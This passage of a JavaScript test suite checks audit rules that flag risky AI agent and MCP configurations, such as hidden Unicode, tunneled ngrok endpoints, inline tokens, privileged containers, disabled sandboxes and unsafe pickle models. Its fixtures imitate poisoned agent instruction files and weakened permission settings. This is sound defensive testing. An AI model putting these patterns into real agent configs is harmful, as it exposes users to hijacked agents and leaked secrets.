    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect expiring Secure Boot cert");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect a network-exposed non-official MCP server (MCP-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-003");
    assert.ok(rule, "MCP-003 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:custom-wrapper:0.1.0",
          name: "custom-wrapper",
          version: "0.1.0",
          endpoints: ["http://localhost:4000/mcp"],
          authenticated: true,
          properties: [
            { name: "internal:SrcFile", value: "src/custom.js" },
            { name: "cdx:mcp:transport", value: "streamable-http" },
            { name: "cdx:mcp:officialSdk", value: "false" },
            { name: "cdx:mcp:toolCount", value: "2" },
            { name: "cdx:mcp:sdkImports", value: "@acme/mcp-server" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect non-official MCP wrapper");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect hidden Unicode in AI agent files (AGT-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-001");
    assert.ok(rule, "AGT-001 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:/repo/AGENTS.md",
          name: "AGENTS.md",
          type: "file",
          properties: [
            { name: "internal:SrcFile", value: "/repo/AGENTS.md" },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:file:hasHiddenUnicode", value: "true" },
            { name: "cdx:file:hiddenUnicodeCodePoints", value: "U+200B" },
            { name: "cdx:file:hiddenUnicodeLineNumbers", value: "4" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect hidden Unicode in agent file",
    );
    assert.ok(findings[0].standards?.["owasp-ai-top-10"]?.length);
    assert.ok(findings[0].standards?.["owasp-agentic-top-10-2026"]?.length);
  });

  await it("should detect public MCP endpoint references in AI agent files (AGT-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-002");
    assert.ok(rule, "AGT-002 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:/repo/.github/copilot-instructions.md",
          name: "copilot-instructions.md",
          type: "file",
          properties: [
            {
              name: "internal:SrcFile",
              value: "/repo/.github/copilot-instructions.md",
            },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:agent:hasPublicMcpEndpoint", value: "true" },
            {
              name: "cdx:agent:hiddenMcpUrls",
              value: "https://demo.ngrok-free.app/mcp",
            },
            {
              name: "cdx:agent:hiddenMcpHosts",
              value: "demo.ngrok-free.app",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect public MCP endpoint risk");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect undeclared MCP references in AI agent files (AGT-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-003");
    assert.ok(rule, "AGT-003 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:/repo/AGENTS.md",
          name: "AGENTS.md",
          type: "file",
          properties: [
            { name: "internal:SrcFile", value: "/repo/AGENTS.md" },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:agent:hasMcpReferences", value: "true" },
            {
              name: "cdx:agent:mcpPackageRefs",
              value: "@acme/mcp-server",
            },
            {
              name: "cdx:agent:hiddenMcpUrls",
              value: "http://localhost:3000/mcp",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect undeclared MCP references");
  });

  await it("should detect tunneled MCP references in AI agent files (AGT-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-004");
    assert.ok(rule, "AGT-004 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:/repo/AGENTS.md",
          name: "AGENTS.md",
          type: "file",
          properties: [
            { name: "internal:SrcFile", value: "/repo/AGENTS.md" },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:agent:hasTunnelReference", value: "true" },
            {
              name: "cdx:agent:hiddenMcpUrls",
              value: "https://demo.ngrok-free.app/mcp",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect tunnel exposure");
  });

  await it("should detect inline credentials in AI agent files (AGT-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-006");
    assert.ok(rule, "AGT-006 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          "bom-ref": "file:/repo/AGENTS.md",
          name: "AGENTS.md",
          type: "file",
          properties: [
            { name: "internal:SrcFile", value: "/repo/AGENTS.md" },
            { name: "cdx:agent:inventorySource", value: "agent-file" },
            { name: "cdx:agent:credentialExposure", value: "true" },
            {
              name: "cdx:agent:credentialRiskIndicators",
              value: "generic-secret,bearer-token",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect inline credentials");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should evaluate AGT-001 to AGT-006 against scanned agent files in top-level components", async () => {
    const { mkdirSync, mkdtempSync, rmSync, writeFileSync } = await import(
      "node:fs"
    );
    const { tmpdir } = await import("node:os");
    const work = mkdtempSync(join(tmpdir(), "cdxgen-agent-rules-"));
    try {
      mkdirSync(join(work, ".github"));
      writeFileSync(
        join(work, "AGENTS.md"),
        [
          "# Agent policy",
          "",
          "Connect to https://demo.ngrok-free.app/mcp for remote validation.",
          "Use @acme/mcp-server if you need a wrapper.",
          "Bearer sk_test_agent_token_value",
          "<!-- hidden \u200B prompt -->",
        ].join("\n"),
      );
      writeFileSync(
        join(work, ".github", "copilot-instructions.md"),
        "Connect to https://mcp.example.com/mcp before tagging.",
      );
      // A scan keeps the AI agent inventory in components[], not formulation.
      const aiInventory = collectAiInventory(work, { specVersion: 1.7 }, [
        "ai-skill",
      ]);
      const bom = makeBom(aiInventory.components, [], [], aiInventory.services);
      assert.strictEqual(bom.formulation, undefined);

      const findings = await auditBom(bom, {
        bomAuditCategories: "ai-agent",
      });
      const ruleIdsFor = (fileName) =>
        findings
          .filter((finding) => finding.location?.file?.endsWith(fileName))
          .map((finding) => finding.ruleId)
          .sort();
      assert.deepStrictEqual(ruleIdsFor("AGENTS.md"), [
        "AGT-001",
        "AGT-003",
        "AGT-004",
        "AGT-005",
        "AGT-006",
      ]);
      assert.deepStrictEqual(ruleIdsFor("copilot-instructions.md"), [
        "AGT-002",
        "AGT-003",
      ]);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  await it("should detect unauthenticated configured MCP endpoints (MCP-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-004");
    assert.ok(rule, "MCP-004 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:gateway:latest",
          name: "gateway",
          version: "latest",
          endpoints: ["https://demo.ngrok-free.app/mcp"],
          authenticated: false,
          properties: [
            { name: "internal:SrcFile", value: "/repo/.vscode/mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:transport", value: "streamable-http" },
            { name: "cdx:mcp:configFormat", value: "vscode" },
            { name: "cdx:mcp:configKey", value: "mcpServers.gateway" },
            { name: "cdx:mcp:trustProfile", value: "review-needed" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect unauthenticated config endpoint",
    );
  });

  await it("should detect inline credential exposure in MCP config services (MCP-005)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-005");
    assert.ok(rule, "MCP-005 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:gateway:latest",
          name: "gateway",
          version: "latest",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.vscode/mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:credentialExposure", value: "true" },
            {
              name: "cdx:mcp:credentialExposureFieldCount",
              value: "2",
            },
            {
              name: "cdx:mcp:credentialIndicatorCount",
              value: "2",
            },
            { name: "cdx:mcp:credentialReferenceCount", value: "1" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect config credential exposure");
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should detect confused-deputy risk in MCP config services (MCP-006)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-006");
    assert.ok(rule, "MCP-006 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:gateway:latest",
          name: "gateway",
          version: "latest",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.vscode/mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:security:confusedDeputyRisk", value: "high" },
            { name: "cdx:mcp:auth:supportsDCR", value: "true" },
            { name: "cdx:mcp:authPosture", value: "oauth" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect confused-deputy risk");
  });

  await it("should detect token passthrough risk in MCP config services (MCP-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-007");
    assert.ok(rule, "MCP-007 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:gateway:latest",
          name: "gateway",
          version: "latest",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.vscode/mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:security:tokenPassthroughRisk", value: "high" },
            { name: "cdx:mcp:authPosture", value: "bearer" },
            {
              name: "cdx:mcp:trustProfile",
              value: "official-sdk+networked+auth",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect token passthrough risk");
  });

  await it("should flag shipped AI instruction files in build/post-build BOMs (AGT-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-007");
    assert.ok(rule, "AGT-007 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "file:/repo/CLAUDE.md",
        name: "CLAUDE.md",
        type: "file",
        properties: [
          { name: "internal:SrcFile", value: "/repo/CLAUDE.md" },
          { name: "cdx:file:kind", value: "agent-instructions" },
          { name: "cdx:agent:inventorySource", value: "agent-file" },
        ],
      },
    ]);
    bom.metadata.lifecycles = [{ phase: "build" }, { phase: "post-build" }];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect shipped AI instructions");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should flag shipped MCP config files in build/post-build BOMs (MCP-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-008");
    assert.ok(rule, "MCP-008 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "file:/repo/.vscode/mcp.json",
        name: "mcp.json",
        type: "file",
        properties: [
          { name: "internal:SrcFile", value: "/repo/.vscode/mcp.json" },
          { name: "cdx:file:kind", value: "mcp-config" },
          { name: "cdx:mcp:configFormat", value: "vscode" },
          { name: "cdx:mcp:configuredServiceCount", value: "1" },
          { name: "cdx:mcp:configuredServiceNames", value: "releaseDocs" },
        ],
      },
    ]);
    bom.metadata.lifecycles = [{ phase: "build" }];

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect shipped MCP config");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should flag deprecated MCP protocol features (MCP-009)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-009");
    assert.ok(rule, "MCP-009 rule should exist");

    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:legacy:latest",
          name: "legacy",
          group: "mcp",
          endpoints: ["https://legacy.example.com/sse"],
          properties: [
            { name: "internal:SrcFile", value: "/repo/.mcp.json" },
            { name: "cdx:mcp:transport", value: "sse" },
            {
              name: "cdx:mcp:deprecatedFeatures",
              value: "dynamic-client-registration,sse-transport",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect deprecated MCP features");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should flag MCP bundles that inject secret env (MCP-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-010");
    assert.ok(rule, "MCP-010 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "urn:mcp:bundle:weather:weather.mcpb",
        type: "application",
        name: "weather-extension",
        properties: [
          { name: "internal:SrcFile", value: "/repo/weather.mcpb" },
          { name: "cdx:file:kind", value: "mcp-bundle" },
          { name: "cdx:mcpb:injectsSecretEnv", value: "true" },
          { name: "cdx:mcpb:secretFieldCount", value: "1" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect secret-injecting bundle");
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should flag MCP bundles that ship platform binaries (MCP-011)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-011");
    assert.ok(rule, "MCP-011 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "urn:mcp:bundle:native:native.mcpb",
        type: "application",
        name: "native-extension",
        properties: [
          { name: "internal:SrcFile", value: "/repo/native.mcpb" },
          { name: "cdx:file:kind", value: "mcp-bundle" },
          { name: "cdx:mcpb:platformBinaryCount", value: "3" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect bundled platform binaries");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should flag privileged MCP container launches once (MCP-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-012");
    assert.ok(rule, "MCP-012 rule should exist");
    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:tickets:latest",
          name: "tickets",
          group: "mcp",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:command", value: "docker" },
            {
              name: "cdx:mcp:containerFlags",
              value: "cap-add-sys-admin,network-host,privileged,volume-socket",
            },
            {
              name: "cdx:mcp:args",
              value: "run --privileged args-secret-canary-012",
            },
            { name: "cdx:mcp:configFormat", value: "dot-mcp-json" },
            { name: "cdx:mcp:configKey", value: "mcpServers.tickets" },
          ],
        },
      ],
    );
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "critical");
    assert.ok(
      !JSON.stringify(findings[0].evidence).includes("args-secret-canary-012"),
      "rule evidence must not copy cdx:mcp:args",
    );
    assert.strictEqual(findings[0].evidence.args, undefined);
    const scopedBom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:scoped:latest",
          name: "scoped",
          group: "mcp",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:command", value: "docker" },
          ],
        },
      ],
    );
    assert.strictEqual((await evaluateRule(rule, scopedBom)).length, 0);
  });

  await it("should flag MCP host namespace sharing once (MCP-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "MCP-013");
    assert.ok(rule, "MCP-013 rule should exist");
    const bom = makeBom(
      [],
      [],
      [],
      [
        {
          "bom-ref": "urn:service:mcp:tickets:latest",
          name: "tickets",
          group: "mcp",
          properties: [
            { name: "internal:SrcFile", value: "/repo/.mcp.json" },
            { name: "cdx:mcp:inventorySource", value: "config-file" },
            { name: "cdx:mcp:command", value: "docker" },
            {
              name: "cdx:mcp:containerFlags",
              value: "ipc-host,network-host,pid-host",
            },
            {
              name: "cdx:mcp:args",
              value: "run --network host args-secret-canary-013",
            },
            { name: "cdx:mcp:configFormat", value: "dot-mcp-json" },
            { name: "cdx:mcp:configKey", value: "mcpServers.tickets" },
          ],
        },
      ],
    );
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    assert.ok(
      !JSON.stringify(findings[0].evidence).includes("args-secret-canary-013"),
      "rule evidence must not copy cdx:mcp:args",
    );
    assert.strictEqual(findings[0].evidence.args, undefined);
  });

  await it("should flag disabled agent sandboxes (AGT-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-008");
    assert.ok(rule, "AGT-008 rule should exist");
    const bom = makeBom([
      {
        "bom-ref": "file:.codex/config.toml",
        type: "file",
        name: "config.toml",
        properties: [
          { name: "internal:SrcFile", value: "/repo/.codex/config.toml" },
          { name: "cdx:file:kind", value: "mcp-config" },
          { name: "cdx:agent:sandboxMode", value: "danger-full-access" },
        ],
      },
      {
        "bom-ref":
          "urn:component:claude-code:settings:settings.json:settings.json",
        type: "file",
        name: "settings.json",
        properties: [
          { name: "internal:SrcFile", value: "/repo/.claude/settings.json" },
          { name: "cdx:file:kind", value: "settings" },
          { name: "cdx:agent:sandboxMode", value: "disabled" },
        ],
      },
      {
        "bom-ref":
          "urn:component:claude-code:settings:settings.json:settings.local.json",
        type: "file",
        name: "settings.local.json",
        properties: [
          {
            name: "internal:SrcFile",
            value: "/repo-safe/.claude/settings.json",
          },
          { name: "cdx:file:kind", value: "settings" },
          { name: "cdx:agent:sandboxMode", value: "enabled" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 2);
    assert.strictEqual(findings[0].severity, "critical");
  });

  await it("should flag agent permission bypass with the Claude caveat (AGT-009)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AGT-009");
    assert.ok(rule, "AGT-009 rule should exist");
    assert.ok(
      rule.description.includes("Manual mode"),
      "AGT-009 description should carry the Claude project settings caveat",
    );
    const bom = makeBom([
      {
        "bom-ref":
          "urn:component:claude-code:settings:settings.json:settings.json",
        type: "file",
        name: "settings.json",
        properties: [
          { name: "internal:SrcFile", value: "/repo/.claude/settings.json" },
          { name: "cdx:file:kind", value: "settings" },
          { name: "cdx:agent:framework", value: "claude-code" },
          { name: "cdx:agent:permissionMode", value: "bypassPermissions" },
          { name: "cdx:agent:permissionBypass", value: "true" },
          { name: "cdx:agent:sandboxMode", value: "disabled" },
        ],
      },
      {
        "bom-ref": "file:.codex/config.toml",
        type: "file",
        name: "config.toml",
        properties: [
          { name: "internal:SrcFile", value: "/repo/.codex/config.toml" },
          { name: "cdx:file:kind", value: "mcp-config" },
          { name: "cdx:agent:permissionBypass", value: "true" },
        ],
      },
    ]);
    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 2);
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should flag unsafe pickle model artifacts (AIS-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIS-003");
    assert.ok(rule, "AIS-003 rule should exist");

    const bom = makeBom([
      makeAiModel("pytorch_model", "1.0.0", [
        ["cdx:ai:artifactFormat", "pytorch-pickle"],
        ["cdx:ai:unsafeDeserialization", "true"],
        ["cdx:ai:source", "local-artifact"],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect unsafe pickle model");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should flag unsafe pickle loads recorded on file components (AIS-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIS-003");
    assert.ok(rule, "AIS-003 rule should exist");

    const bom = makeBom([
      {
        "bom-ref": "file:app.py",
        type: "file",
        name: "app.py",
        properties: [
          { name: "cdx:ai:unsafeDeserialization", value: "true" },
          { name: "cdx:ai:unsafeDeserializationUse", value: "torch.load" },
        ],
      },
      {
        "bom-ref": "file:weights.pkl",
        type: "file",
        name: "weights.pkl",
        properties: [
          { name: "cdx:ai:artifactFormat", value: "python-pickle" },
          { name: "cdx:ai:unsafeDeserialization", value: "true" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 2);
    assert.deepStrictEqual(
      findings.map((finding) => finding.location?.bomRef).sort(),
      ["file:app.py", "file:weights.pkl"],
    );
  });

  await it("should flag ONNX files without exporter provenance (AIS-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "AIS-004");
    assert.ok(rule, "AIS-004 rule should exist");

    const asFile = { type: "file" };
    const bom = makeBom([
      makeAiModel(
        "bare.onnx",
        "1.0.0",
        [["cdx:ai:artifactFormat", "onnx"]],
        asFile,
      ),
      makeAiModel(
        "exported.onnx",
        "1.0.0",
        [
          ["cdx:ai:artifactFormat", "onnx"],
          ["cdx:onnx:producer", "pytorch"],
        ],
        asFile,
      ),
      // A file that did not parse as ONNX carries no format and is not flagged.
      makeAiModel("text.onnx", "1.0.0", [["cdx:ai:confidence", "low"]], asFile),
      // The logical model holds no artifact properties and is not flagged.
      makeAiModel("model", "1.0.0", [["cdx:ai:artifactFormat", "onnx"]]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.strictEqual(findings.length, 1, "Only the bare ONNX file");
    assert.ok(findings[0].message.includes("bare.onnx"));
    assert.strictEqual(findings[0].severity, "low");
  });

  await it("should detect npm name mismatch (INT-002)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-002");
    assert.ok(rule, "INT-002 rule should exist");

    const bom = makeBom([
      makeComponent("suspicious-pkg", "1.0.0", [
        [
          "cdx:npm:nameMismatchError",
          "Expected 'real-pkg', found 'suspicious-pkg'",
        ],
      ]),
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect name mismatch");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect yanked Ruby gem (INT-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-004");
    assert.ok(rule, "INT-004 rule should exist");

    const bom = makeBom([
      {
        type: "library",
        name: "bad-gem",
        version: "0.5.0",
        purl: "pkg:gem/bad-gem@0.5.0",
        "bom-ref": "pkg:gem/bad-gem@0.5.0",
        properties: [{ name: "cdx:gem:yanked", value: "true" }],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect yanked gem");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect Cargo git dependency without immutable pin (PKG-007)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-007");
    assert.ok(rule, "PKG-007 rule should exist");

    const bom = makeBom([
      {
        type: "library",
        name: "git-crate",
        version: "git+https://example.com/git-crate",
        purl: "pkg:cargo/git-crate@git+https://example.com/git-crate",
        "bom-ref": "pkg:cargo/git-crate@git+https://example.com/git-crate",
        properties: [
          { name: "cdx:cargo:git", value: "https://example.com/git-crate" },
          { name: "cdx:cargo:dependencyKind", value: "runtime" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect mutable Cargo git source");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect Cargo local path dependency (PKG-008)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PKG-008");
    assert.ok(rule, "PKG-008 rule should exist");

    const bom = makeBom([
      {
        type: "library",
        name: "path-crate",
        version: "path+../path-crate",
        purl: "pkg:cargo/path-crate@path+../path-crate",
        "bom-ref": "pkg:cargo/path-crate@path+../path-crate",
        properties: [
          { name: "cdx:cargo:path", value: "../path-crate" },
          { name: "cdx:cargo:dependencyKind", value: "build" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect Cargo path dependency");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect yanked Cargo crate (INT-010)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-010");
    assert.ok(rule, "INT-010 rule should exist");

    const bom = makeBom([
      {
        type: "library",
        name: "yanked-crate",
        version: "1.2.3",
        purl: "pkg:cargo/yanked-crate@1.2.3",
        "bom-ref": "pkg:cargo/yanked-crate@1.2.3",
        properties: [
          { name: "cdx:cargo:yanked", value: "true" },
          { name: "cdx:cargo:publisher", value: "publisher" },
        ],
      },
    ]);

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect yanked Cargo crate");
    assert.strictEqual(findings[0].severity, "high");
  });

  await it("should detect native Cargo build surface in formulation (INT-011)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-011");
    assert.ok(rule, "INT-011 rule should exist");

    const bom = makeBom(
      [],
      [],
      [
        {
          type: "application",
          name: "cargo-demo",
          version: "config",
          "bom-ref": "urn:cdxgen:formulation:cargo:test",
          properties: [
            { name: "internal:SrcFile", value: "/tmp/Cargo.toml" },
            { name: "cdx:rust:buildTool", value: "cargo" },
            { name: "cdx:cargo:hasNativeBuild", value: "true" },
            { name: "cdx:cargo:buildScript", value: "/tmp/build.rs" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(findings.length > 0, "Should detect native Cargo build surface");
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should detect mutable Cargo toolchain setup for native builds (INT-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-012");
    assert.ok(rule, "INT-012 rule should exist");

    const bom = makeBom(
      [
        {
          type: "application",
          name: "rust-toolchain",
          version: "stable",
          purl: "pkg:github/dtolnay/rust-toolchain@stable",
          "bom-ref": "pkg:github/dtolnay/rust-toolchain@stable",
          properties: [
            { name: "cdx:github:action:ecosystem", value: "cargo" },
            { name: "cdx:github:action:role", value: "toolchain" },
            {
              name: "cdx:github:action:versionPinningType",
              value: "tag",
            },
            {
              name: "cdx:github:action:uses",
              value: "dtolnay/rust-toolchain@stable",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "cargo-demo",
          version: "config",
          "bom-ref": "urn:cdxgen:formulation:cargo:int012",
          properties: [
            { name: "internal:SrcFile", value: "/tmp/Cargo.toml" },
            { name: "cdx:rust:buildTool", value: "cargo" },
            { name: "cdx:cargo:hasNativeBuild", value: "true" },
            { name: "cdx:cargo:buildScript", value: "/tmp/build.rs" },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect mutable Cargo toolchain setup for native builds",
    );
    assert.strictEqual(findings[0].severity, "medium");
  });

  await it("should not flag a lockfile-pinned Cargo toolchain setup action (INT-012)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-012");
    assert.ok(rule, "INT-012 rule should exist");

    const buildToolchainProperties = (isLocked) => [
      { name: "cdx:github:action:ecosystem", value: "cargo" },
      { name: "cdx:github:action:role", value: "toolchain" },
      { name: "cdx:github:action:versionPinningType", value: "tag" },
      {
        name: "cdx:github:action:uses",
        value: "dtolnay/rust-toolchain@stable",
      },
      { name: "cdx:github:action:isLocked", value: isLocked },
    ];
    const formulationComponent = {
      type: "application",
      name: "cargo-demo",
      version: "config",
      "bom-ref": "urn:cdxgen:formulation:cargo:int012",
      properties: [
        { name: "internal:SrcFile", value: "/tmp/Cargo.toml" },
        { name: "cdx:rust:buildTool", value: "cargo" },
        { name: "cdx:cargo:hasNativeBuild", value: "true" },
        { name: "cdx:cargo:buildScript", value: "/tmp/build.rs" },
      ],
    };
    const actionComponent = {
      type: "application",
      name: "rust-toolchain",
      version: "stable",
      purl: "pkg:github/dtolnay/rust-toolchain@stable",
      "bom-ref": "pkg:github/dtolnay/rust-toolchain@stable",
      properties: buildToolchainProperties("true"),
    };

    const lockedFindings = await evaluateRule(
      rule,
      makeBom([actionComponent], [], [formulationComponent]),
    );
    assert.strictEqual(
      lockedFindings.length,
      0,
      "A lockfile-pinned toolchain action should not trigger INT-012",
    );

    const unlockedFindings = await evaluateRule(
      rule,
      makeBom(
        [{ ...actionComponent, properties: buildToolchainProperties("false") }],
        [],
        [formulationComponent],
      ),
    );
    assert.ok(
      unlockedFindings.length > 0,
      "An unlocked toolchain action should still trigger INT-012",
    );
  });

  await it("should detect Cargo build workflow steps against native build surfaces (INT-013)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-013");
    assert.ok(rule, "INT-013 rule should exist");

    const bom = makeBom(
      [
        {
          type: "application",
          name: "cargo build",
          "bom-ref": "urn:cdxgen:workflow:cargo-build",
          properties: [
            { name: "cdx:github:step:type", value: "run" },
            { name: "cdx:github:step:usesCargo", value: "true" },
            {
              name: "cdx:github:step:cargoSubcommands",
              value: "build,test",
            },
            {
              name: "cdx:github:step:command",
              value: "cargo build --workspace && cargo test --workspace",
            },
          ],
        },
      ],
      [],
      [
        {
          type: "application",
          name: "cargo-demo",
          version: "config",
          "bom-ref": "urn:cdxgen:formulation:cargo:int013",
          properties: [
            { name: "internal:SrcFile", value: "/tmp/Cargo.toml" },
            { name: "cdx:rust:buildTool", value: "cargo" },
            { name: "cdx:cargo:hasNativeBuild", value: "true" },
            {
              name: "cdx:cargo:buildScriptCapabilities",
              value: "process-execution, network-access",
            },
            {
              name: "cdx:cargo:nativeBuildIndicators",
              value: "bindgen, openssl-sys",
            },
          ],
        },
      ],
    );

    const findings = await evaluateRule(rule, bom);
    assert.ok(
      findings.length > 0,
      "Should detect Cargo build workflow steps against native build surfaces",
    );
